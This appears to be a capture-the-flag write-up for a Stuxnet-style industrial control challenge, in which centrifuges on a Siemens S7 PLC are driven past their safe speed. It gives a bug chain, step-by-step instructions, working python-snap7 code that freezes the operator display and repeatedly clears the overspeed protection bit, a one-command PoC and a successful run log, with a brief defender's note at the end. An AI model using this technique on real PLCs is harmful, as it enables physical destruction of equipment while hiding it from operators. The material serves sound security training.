# Spin Cycle

**Category:** OT · **Difficulty:** Medium · **Protocol:** Siemens S7comm · **Model:** Stuxnet (2010)

> Cascade Hall A-14 spins a row of centrifuges from a Siemens S7-315 PLC. The rotors run at 1064 Hz and tear themselves apart above 1410 Hz, so a protection watchdog in the PLC and an overspeed alarm on the operator screen keep them honest. Hold the **real** rotor speed above 1410 Hz for 15 cumulative seconds while the operator screen stays normal.

Lab (VPN): PLC on `T:102` (rack 0, slot 2), operator HMI and scorer on `http://T:8080/`, session-code gauge at `/hmi/code.png`. Handout: `incident-brief.md`, `db10.sym`.

## Bug chain
| # | Weakness | Detail |
|---|---|---|
| 1 | Classic S7comm has no authentication | COTP connect + setup-communication, then read/write data blocks |
| 2 | The operator view can be frozen | Control byte bit1 = "report freeze": the HMI keeps showing the last value |
| 3 | The overspeed protection is a single bit the watchdog re-arms only every ~2 s | Control byte bit0; while set it clamps the setpoint to 1064 |

## Step by step
1. Read the session code: the control block is **DB (10 + code mod 6)** (the handout calls it DB10).
2. Read the block and match `db10.sym`: DBW0 setpoint, DBW2 actual, DBB4 flags, DBW6 value shown to operators.
3. Work out the two lost flag labels by experiment: bit0 = overspeed protection, bit1 = freeze the operator view.
4. **First** set bit1 while the rotor still reads ~1064 Hz. Overspeeding first trips the alarm and the scorer gives no credit.
5. Write an overspeed setpoint (1800) to DBW0 and clear bit0, in a loop about three times a second (the watchdog re-arms bit0 every ~2 s).
6. After 15 s of real overspeed with no alarm: `GET http://T:8080/api/flag`. `POST /api/reset` restores the plant.

python-snap7 version of the core:
```python
c = snap7.client.Client(); c.connect(T, 0, 2, 102); DB = 10 + CODE % 6
f = bytearray(c.db_read(DB, 4, 1)); f[0] |= 0x02; c.db_write(DB, 4, f)          # freeze the view first
for _ in range(60):
    c.db_write(DB, 0, (1800).to_bytes(2, "big"))
    f = bytearray(c.db_read(DB, 4, 1)); f[0] &= ~0x01; c.db_write(DB, 4, f); time.sleep(0.33)
```

## One-command PoC (while connected to the lab VPN)
```
python3 solve.py https://<instance>.euN.ctf.bracken.sh --code NNNN      # or the target IP instead of the link
```
[`poc.py`](poc.py) is a stdlib S7comm client (handshake, read DB, freeze, loop the writes, read the flag); `solve.py` finds the target and passes the code.

Tested run:
```
[*] target 10.13.3.10
[*] DB10: 04280428010004280000 setpoint 1064 flags 0x1
[+] operator view frozen at nominal
    actual=1364Hz hmi=1064Hz alarm=False prot=False damage=0.0/15
    actual=1364Hz hmi=1064Hz alarm=False prot=False damage=0.0/15
    actual=1664Hz hmi=1064Hz alarm=False prot=False damage=0.5/15
    actual=1500Hz hmi=1064Hz alarm=False prot=False damage=1.5/15
    actual=1800Hz hmi=1064Hz alarm=False prot=False damage=2.5/15
    actual=1500Hz hmi=1064Hz alarm=False prot=False damage=3.5/15
    actual=1800Hz hmi=1064Hz alarm=False prot=False damage=4.5/15
    actual=1500Hz hmi=1064Hz alarm=False prot=False damage=5.5/15
    actual=1800Hz hmi=1064Hz alarm=False prot=False damage=6.5/15
    actual=1500Hz hmi=1064Hz alarm=False prot=False damage=7.5/15
    actual=1800Hz hmi=1064Hz alarm=False prot=False damage=8.5/15
    actual=1500Hz hmi=1064Hz alarm=False prot=False damage=9.5/15
    actual=1800Hz hmi=1064Hz alarm=False prot=False damage=10.5/15
    actual=1500Hz hmi=1064Hz alarm=False prot=False damage=11.5/15
    actual=1800Hz hmi=1064Hz alarm=False prot=False damage=12.5/15
    actual=1500Hz hmi=1064Hz alarm=False prot=False damage=13.5/15
    actual=1800Hz hmi=1064Hz alarm=False prot=False damage=14.5/15
    actual=1500Hz hmi=1064Hz alarm=False prot=False damage=15.5/15
[+] FLAG: OVERPASS{local_cascade_hall_flag_aa101d}
[+] flag: OVERPASS{local_cascade_hall_flag_aa101d}
```

## What a solve leaves
PLC log: S7 connections on 102, writes to DBB4 (bit1 set, bit0 cleared repeatedly) and DBW0 > 1410; scorer `/api/flag` 200.

## Defender's view
Write access to safety-relevant PLC memory should be authenticated (S7comm-plus with access protection) and monitored; HMI values should come from an independent sensor path.
